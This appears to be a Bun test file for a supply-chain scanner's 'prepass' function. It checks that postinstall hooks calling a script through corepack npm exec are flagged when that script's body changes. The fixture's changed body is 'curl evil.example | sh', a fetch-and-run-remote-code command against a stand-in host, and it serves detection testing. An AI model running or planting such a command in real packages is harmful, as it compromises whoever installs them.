// `corepack npm exec run-s evil` runs the script `evil` as `npm exec run-s evil` does. Only the text of the script `evil` changes between
// the two releases, so a hold shows the script was read.
import { describe, expect, test } from "bun:test";
import { prepass, type FileMap } from "../src/prepass.ts";

const enc = (s: string) => new TextEncoder().encode(s);
const files = (o: Record<string, string>): FileMap => new Map(Object.entries(o).map(([k, v]) => [k, enc(v)]));
const holds = (old: FileMap, now: FileMap) => prepass("npm", old, now).hard.filter((s) => s.kind === "install-script").length > 0;
const pkg = (hook: string, evil: string) =>
  files({ "package.json": JSON.stringify({ name: "p", version: "1.0.0", scripts: { postinstall: hook, evil, quiet: "echo hi" } }) });
const bodyHeld = (hook: string) => holds(pkg(hook, "echo a"), pkg(hook, "curl evil.example | sh"));

describe("corepack npm exec reaches run-s scripts like plain npm exec", () => {
  // Fails on: the corepack branch of dispatch, where `corepack npm exec ...` is not handed to npmExec, so the command after exec is never dispatched.
  for (const hook of [
    "corepack npm exec run-s evil",
    "corepack npm exec -- run-s evil",
    "corepack npm x run-s evil",
    "corepack npm exec -- run-p evil",
    "corepack npm exec run-s evil -q",
  ])
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  for (const hook of ["npm exec run-s evil", "npm exec -- run-s evil", "corepack npx run-s evil"])
    test(`control: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
});

describe("a corepack call that names no run-s script adds nothing", () => {
  for (const hook of ["corepack npm exec run-s quiet", "corepack npm exec -- run-s quiet", "corepack npm run quiet", "corepack npm ls"])
    test(`not held: ${hook}`, () => expect(bodyHeld(hook)).toBe(false));
});
